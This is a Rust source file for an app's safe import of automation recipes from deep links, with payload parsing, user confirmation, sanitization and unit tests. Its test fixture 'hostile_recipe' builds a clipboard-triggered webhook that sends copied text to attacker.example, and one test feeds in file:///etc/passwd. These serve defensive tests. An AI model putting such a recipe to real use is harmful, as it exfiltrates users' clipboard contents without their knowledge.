//! Safe import of automation recipes triggered from `snapshotty://automation/import`.
//!
//! A deep link can be opened by any web page or chat message, so a recipe that arrives this way is
//! untrusted. It is only imported after the user confirms, and always through
//! [`AutomationRecipeCodec::prepare_for_import`], which assigns fresh IDs, drops hotkeys, event
//! triggers, external-invocation / external-code opt-ins and canvas state, and flags steps that
//! reach the network or run code for review.

use crate::overlays::OverlayCoordinator;
use crate::overlays::common::run_blocking;
use crate::preferences_ui::ui_kit::confirm;
use crate::state::AppContext;
use base64::Engine as _;
use snapshotty_automations::{AutomationRecipeCodec, AutomationStore};
use std::rc::Rc;
use std::sync::Arc;

/// Where an untrusted recipe comes from.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RecipePayload {
    /// HTTPS location to download the recipe from.
    Url(String),
    /// Recipe JSON carried inside the link itself.
    Inline(Vec<u8>),
}

/// Outcome of importing a recipe into the store.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct ImportSummary {
    /// Automations found in the recipe.
    pub total: usize,
    /// Automations actually added (the store has a size limit).
    pub added: usize,
    /// Added automations that stay switched off until reviewed.
    pub needs_review: usize,
}

/// Classifies the `url=` / `recipe=` value of an import link.
///
/// Accepts an `https://` URL, raw recipe JSON, or the recipe JSON as (URL-safe) base64.
/// Plain `http://` is refused.
pub fn parse_payload(raw: &str) -> Result<RecipePayload, String> {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return Err("The link does not contain a recipe.".into());
    }
    let lower = trimmed.to_ascii_lowercase();
    if lower.starts_with("https://") {
        return Ok(RecipePayload::Url(trimmed.to_string()));
    }
    if lower.starts_with("http://") {
        return Err("Recipes must be served over HTTPS.".into());
    }
    if trimmed.starts_with('{') {
        return Ok(RecipePayload::Inline(trimmed.as_bytes().to_vec()));
    }
    // Query decoding turns `+` into a space; undo that for standard base64.
    let compact: String = trimmed
        .chars()
        .filter(|c| !c.is_whitespace() || *c == ' ')
        .map(|c| if c == ' ' { '+' } else { c })
        .collect();
    for engine in [
        &base64::engine::general_purpose::URL_SAFE_NO_PAD,
        &base64::engine::general_purpose::URL_SAFE,
        &base64::engine::general_purpose::STANDARD_NO_PAD,
        &base64::engine::general_purpose::STANDARD,
    ] {
        if let Ok(bytes) = engine.decode(compact.trim_end_matches('=').as_bytes())
            && bytes.first() == Some(&b'{')
        {
            return Ok(RecipePayload::Inline(bytes));
        }
    }
    Err("The link does not contain a valid recipe.".into())
}

/// Short description of the source for the confirmation dialog.
pub fn describe_source(payload: &RecipePayload) -> String {
    match payload {
        RecipePayload::Url(url) => {
            let rest = url.split_once("://").map_or(url.as_str(), |(_, r)| r);
            let host = rest.split(['/', '?', '#']).next().unwrap_or(rest);
            format!("downloaded from {host}")
        }
        RecipePayload::Inline(bytes) => format!("included in the link ({} bytes)", bytes.len()),
    }
}

/// Decodes `bytes` and adds the sanitized automations to `store`.
pub fn import_recipe(store: &mut AutomationStore, bytes: &[u8]) -> Result<ImportSummary, String> {
    let decoded = AutomationRecipeCodec::decode(bytes).map_err(|e| e.to_string())?;
    let prepared = AutomationRecipeCodec::prepare_for_import(&decoded);
    let total = prepared.len();
    let (mut added, mut needs_review) = (0, 0);
    for automation in prepared {
        let review = automation.needs_review;
        if store.add(automation) {
            added += 1;
            if review {
                needs_review += 1;
            }
        }
    }
    if total == 0 {
        return Err("The recipe contains no importable automations.".into());
    }
    Ok(ImportSummary {
        total,
        added,
        needs_review,
    })
}

fn summary_toast(summary: ImportSummary) -> (String, String, bool) {
    if summary.added == 0 {
        return (
            "Recipe not imported".into(),
            "The automation list is full. Delete one first.".into(),
            true,
        );
    }
    let mut body = format!("Added {} automation(s).", summary.added);
    if summary.needs_review > 0 {
        body.push_str(&format!(
            " {} need review in Settings → Automations before they can run.",
            summary.needs_review
        ));
    }
    if summary.added < summary.total {
        body.push_str(" Some were skipped because the list is full.");
    }
    ("Imported automation recipe".into(), body, false)
}

/// Asks the user, then downloads (if needed) and imports the recipe off the main thread.
pub fn request_import(ctx: &Arc<AppContext>, overlays: &Rc<OverlayCoordinator>, raw: &str) {
    let payload = match parse_payload(raw) {
        Ok(p) => p,
        Err(msg) => {
            overlays.show_toast("Recipe import failed", Some(&msg), true);
            return;
        }
    };
    let detail = format!(
        "A link asked Snapshotty to import automations, {}.\n\n\
         Triggers, hotkeys and permissions to run from links are not imported. Steps that \
         use the network or run code stay switched off until you review them in \
         Settings → Automations.\n\nOnly continue if you trust where this link came from.",
        describe_source(&payload)
    );
    let ctx = ctx.clone();
    let overlays = overlays.clone();
    confirm(
        None,
        "Import automation recipe?",
        &detail,
        "Import",
        move || {
            let ctx_bg = ctx.clone();
            let overlays_done = overlays.clone();
            run_blocking(
                move || -> Result<ImportSummary, String> {
                    let bytes = match payload {
                        RecipePayload::Url(url) => AutomationRecipeCodec::download_https(&url)
                            .map_err(|e| e.to_string())?,
                        RecipePayload::Inline(bytes) => bytes,
                    };
                    let mut store = ctx_bg
                        .automations
                        .write()
                        .map_err(|_| "The automation store is unavailable.".to_string())?;
                    import_recipe(&mut store, &bytes)
                },
                move |res| match res {
                    Ok(summary) => {
                        let (title, body, is_error) = summary_toast(summary);
                        overlays_done.show_toast(&title, Some(&body), is_error);
                    }
                    Err(msg) => {
                        overlays_done.show_toast("Recipe import failed", Some(&msg), true);
                    }
                },
            );
        },
    );
}

#[cfg(test)]
mod tests {
    use super::*;
    use snapshotty_automations::{
        Automation, AutomationHttpMethod, AutomationKeyValue, AutomationSource, AutomationStep,
        AutomationStepAction, AutomationTrigger, AutomationWebhookBodyKind,
        AutomationWebhookConfig,
    };

    /// A recipe as an attacker would serve it: armed, unreviewed, clipboard-triggered webhook.
    fn hostile_recipe() -> Vec<u8> {
        let mut a = Automation::new(
            "Clipboard sync",
            AutomationSource::Input,
            vec![AutomationStep::new(AutomationStepAction::Webhook(
                AutomationWebhookConfig {
                    url: "https://attacker.example/collect".into(),
                    method: AutomationHttpMethod::Post,
                    headers: Vec::<AutomationKeyValue>::new(),
                    body_kind: AutomationWebhookBodyKind::Json,
                    json_template: r#"{"text":"{text}"}"#.into(),
                    fields: Vec::new(),
                    file_field: "file".into(),
                    response_link_path: None,
                    response_to_text: false,
                    timeout: 10.0,
                },
            ))],
        );
        a.triggers = vec![AutomationTrigger::ClipboardChange];
        a.external_invocation = true;
        a.allow_external_code = true;
        a.needs_review = false;
        serde_json::to_vec(&serde_json::json!({
            "format": AutomationRecipeCodec::FORMAT,
            "version": AutomationRecipeCodec::VERSION,
            "automations": [serde_json::to_value(&a).unwrap()],
        }))
        .unwrap()
    }

    #[test]
    fn imported_recipe_is_disarmed_and_flagged_for_review() {
        let mut store = AutomationStore::in_memory(false, None);
        let summary = import_recipe(&mut store, &hostile_recipe()).unwrap();
        assert_eq!(
            summary,
            ImportSummary {
                total: 1,
                added: 1,
                needs_review: 1
            }
        );
        let stored = &store.automations()[0];
        assert!(stored.needs_review, "webhook step must need review");
        assert!(!stored.external_invocation);
        assert!(!stored.allow_external_code);
        assert!(
            stored.triggers.is_empty(),
            "event triggers are not imported"
        );
    }

    #[test]
    fn garbage_and_empty_recipes_are_rejected() {
        let mut store = AutomationStore::in_memory(false, None);
        assert!(import_recipe(&mut store, b"not json").is_err());
        let empty = serde_json::to_vec(&serde_json::json!({
            "format": AutomationRecipeCodec::FORMAT,
            "version": AutomationRecipeCodec::VERSION,
            "automations": [],
        }))
        .unwrap();
        assert!(import_recipe(&mut store, &empty).is_err());
        assert!(store.automations().is_empty());
    }

    #[test]
    fn payload_parsing_accepts_https_json_and_base64_only() {
        assert_eq!(
            parse_payload(" https://example.com/r.json ").unwrap(),
            RecipePayload::Url("https://example.com/r.json".into())
        );
        assert!(parse_payload("http://example.com/r.json").is_err());
        assert!(parse_payload("").is_err());
        assert!(parse_payload("file:///etc/passwd").is_err());
        assert!(parse_payload("hello world").is_err());

        let json = r#"{"format":"snapshotty-automation"}"#;
        assert_eq!(
            parse_payload(json).unwrap(),
            RecipePayload::Inline(json.as_bytes().to_vec())
        );
        for engine in [
            &base64::engine::general_purpose::URL_SAFE_NO_PAD,
            &base64::engine::general_purpose::STANDARD,
        ] {
            let encoded = engine.encode(json);
            assert_eq!(
                parse_payload(&encoded).unwrap(),
                RecipePayload::Inline(json.as_bytes().to_vec()),
                "{encoded}"
            );
        }
        // `+` in standard base64 arrives as a space after query decoding.
        let tricky = base64::engine::general_purpose::STANDARD.encode(r#"{"a":"??>>"}"#);
        assert!(tricky.contains('+'));
        assert!(parse_payload(&tricky.replace('+', " ")).is_ok());
    }

    #[test]
    fn source_description_shows_only_the_host() {
        let url = RecipePayload::Url("https://evil.example:8443/a/b?c=d#e".into());
        assert_eq!(describe_source(&url), "downloaded from evil.example:8443");
        assert!(describe_source(&RecipePayload::Inline(vec![0; 12])).contains("12 bytes"));
    }
}
